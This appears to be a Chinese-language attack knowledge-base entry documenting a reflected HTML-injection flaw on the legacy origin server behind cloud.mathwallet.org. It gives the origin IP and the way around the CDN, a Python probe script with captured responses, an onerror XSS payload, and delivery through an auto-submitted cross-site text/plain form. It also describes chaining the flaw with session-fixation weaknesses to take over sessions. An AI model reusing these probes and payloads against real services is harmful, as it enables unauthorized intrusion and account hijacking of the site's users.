# 旧 cloud 源站 /api/apiTools/analytics：已挂载动作 + 单引号 → 原始 POST body 逐字节回显进 text/html

## 0. 一句话原理

`POST /api/apiTools/analytics?v=1.0` 在旧 cloud 源站（`47.243.103.241:443`，SNI/Host = `cloud.mathwallet.org`）
是**真实挂载**的匿名动作：正常参数走业务分支，返回 `{"success":true,"data":[],"message":""}`。

当请求体里**任一字段含单引号 `'`** 时，服务端会把 `php://input` 的**整段原始请求体逐字节**前置到响应正文最前面，
不做任何 HTML 实体编码，然后把正常业务 JSON 接在后面；响应头是 `Content-Type: text/html; charset=UTF-8`。

⇒ 回显由输入内容**确定性触发**（同 body 去掉单引号即完全不回显），构成该源上的反射型输入 / HTML 注入面。

## 1. 与既有条目的区别（先看这里，避免重复劳动）

| kb 条目 | 主机 | 路由状态 | 触发条件 |
|---|---|---|---|
| `mathwallet-s1-post-body-php-input-text-html-reflect-6-action` (931) | s1.mathwallet.org | 200 已挂载（6 个动作） | 带 body 即回显 |
| `mathwallet-s1-cloud-404-route-post-body-raw-echo-html` (1250) | s1 + 旧 cloud | **404 未挂载路由** | 带 body 即回显 |
| **本条** | **旧 cloud 源站** | **200 已挂载动作（业务 success）** | **body 含单引号才回显** |

→ 遇到「正常参数回 39B 纯 JSON、看不出回显」的 cloud 动作，不要直接判否：先加一个单引号复测。

## 2. 前置条件

- 能连到旧 cloud 源站 `47.243.103.241:443`，且 TLS SNI 与 HTTP Host 都必须保持 `cloud.mathwallet.org`。
  公网 DNS 上该域名已指向 CloudFront 的停服静态页，直接按域名访问拿不到旧网关。
- **无需**账号 / Cookie / DEVICETOKEN / 时间戳签名 / 自定义头。
- 回显的是 `php://input` 原始字节，所以：**不要**用会重编码 `<` 的序列化方式；要真标签请用 `text/plain` 或裸 body。

## 3. 一条命令定性（两个对照请求）

```python
# raw CONNECT 47.243.103.241:443 + TLS SNI cloud.mathwallet.org，
# 经平台代理时用 CONNECT；本地直连可换成 --connect-to / --resolve
import hashlib, socket, ssl, json

HOST, IP, SNI = "cloud.mathwallet.org", "47.243.103.241", "cloud.mathwallet.org"

def post(body: bytes):
    req = (b"POST /api/apiTools/analytics?v=1.0 HTTP/1.1\r\n"
           b"Host: cloud.mathwallet.org\r\n"
           b"Content-Type: application/x-www-form-urlencoded\r\n"
           b"Connection: close\r\n"
           b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body)
    # CONNECT 到 IP，再在隧道内按 SNI 握手；或在能直连的环境直接
    # s = socket.create_connection((IP, 443)); s = ctx.wrap_socket(s, server_hostname=SNI)
    s.sendall(req)
    data = b""
    while True:
        c = s.recv(65535)
        if not c: break
        data += c
    head, _, payload = data.partition(b"\r\n\r\n")
    return head, payload

B0 = b'data={"type":"event","data":{"app":"www","event":"click","name":"mw44964a"}}'
B1 = b'data={"type":"event","data":{"app":"www","event":"click","name":"mw44964a\'"}}'

h0, p0 = post(B0)
h1, p1 = post(B1)
print("base len", len(B0), "resp", len(p0), "echo", p0.startswith(B0))
print("quote len", len(B1), "resp", len(p1), "echo", p1.startswith(B1))
print("byte_identical", hashlib.sha256(p1[:len(B1)]).hexdigest() == hashlib.sha256(B1).hexdigest())
print("delta == body_len", len(p1) - len(p0) == len(B1))
```

### 实测结果（两次相邻、间隔 ≥7s）

```
# ① 无单引号
HTTP/1.1 200 OK
Server: nginx/1.20.1
X-Powered-By: PHP/7.4.0
Content-Type: text/html; charset=UTF-8
Content-Length: 39

{"success":true,"data":[],"message":""}
# len=39  sha256 ec9fcc4bd6b6861df27dd7d6de7e0f8ee0a15b98253de58afd8eb93f39a2ae02  echo_prefix=false  2.996s

# ② 仅 name 末尾加一个单引号（body 77B）
HTTP/1.1 200 OK
Server: nginx/1.20.1
X-Powered-By: PHP/7.4.0
Content-Type: text/html; charset=UTF-8
Content-Length: 116

data={"type":"event","data":{"app":"www","event":"click","name":"mw44964a'"}}{"success":true,"data":[],"message":""}
# len=116  sha256 d913a09cdd8ac8592a2d25bfb3198ce1903925c9ecc52513d9e23d1f2c8cf49d  echo_prefix=true  2.648s
```

判据三条，缺一不算：

1. `Content-Type: text/html; charset=UTF-8`（不是 JSON）；
2. 响应长度 = 基线 + 请求体长度（39 + 77 = 116）；
3. 响应前 `len(body)` 字节与请求体 **sha256 相同**（逐字节、未做实体编码），其后才是业务 JSON。

## 4. 载荷形态（要真标签时）

```http
POST /api/apiTools/analytics?v=1.0 HTTP/1.1
Host: cloud.mathwallet.org
Content-Type: text/plain
Content-Length: <n>

data={"type":"event","data":{"app":"www","event":"click","name":"mw'<img src=x onerror=window.__mw44964a=1>"}}
```

要点：

- 必须含**至少一个单引号**，否则不触发回显；
- 必须保真 `<` `>`：`application/x-www-form-urlencoded` 若被客户端序列化会把 `<` 变成 `%3C`，回显也带 `%3C`，标签不成立；
- 投递端：POST body 无法放链接里，只能由攻击者页面自动提交 `enctype="text/plain"` 的跨站表单；
- 回显在正文最前面，前面的 `data={"type":...` 是文本节点，不会阻止后面的标签被解析。

## 5. 本轮未做的验证（别越级宣称）

- ❌ 未跑无头浏览器断言标签真实执行 `window.__mw44964a === 1`；
- ❌ 未检查响应头是否有 CSP / X-Content-Type-Options / X-Frame-Options；
- ❌ 未投递任何持久化 payload。

⇒ 当前定性只能是 **「已挂载动作上的反射型输入 / HTML 注入点」**。补齐第 4 节浏览器断言 + 头部检查后才可升级为实锤反射型 XSS。

## 6. 已证否 / 阴性面

- **SQL 注入不成立**：无 MySQL/PHP 驱动报错原文；时差 2.996s vs 2.648s 不稳定、不 ≥2s 分叉；`data` 两次均为 `[]`，无行数/布尔分叉。单引号只是把 echo 分支打开，不是 SQL 解析。
- 不带单引号 → 39B 纯 JSON，**不要**据此判「该动作无回显」。
- 拿到的页面是停服公告/静态页 → 没打到源站（CloudFront），补 `--connect-to` 或 raw CONNECT + SNI。
- 只看到 `%3C` → body 被 urlencoded 序列化，换 `text/plain` 裸 body。
- 该源上同类失败参考：`apiOrder/createUserTokenOrder` 的 body 前置回显被 `channel` 字段校验挡住（kb negative `mathwallet-s1-旧-cloud-源站-apiorder-createusertokenorder-的请求体前…`）——不是所有动作都能进回显分支。

## 7. 链式价值

同源（`cloud.mathwallet.org`）已确认会自动带上 `PHPSESSID`，且该网关采纳客户端自选 PHPSESSID、登录后不轮换
（kb `mathwallet-cloud-phpsessid-session-fixation-cross-deploy` / `mathwallet-s1-phpsessid-domain-cookie-plant-session-fixation`）。
一旦把本条的反射输入升级为同源脚本执行（补第 4 节验证后），即可在同一源内直接读写会话相关接口，等于又一个会话预置/固定入口。

## 8. 产物

`/opt/artex/data/tasks/235/i44964/probe_analytics_44964_p2.json`（两次原始响应 + sha + 长度 + 时延）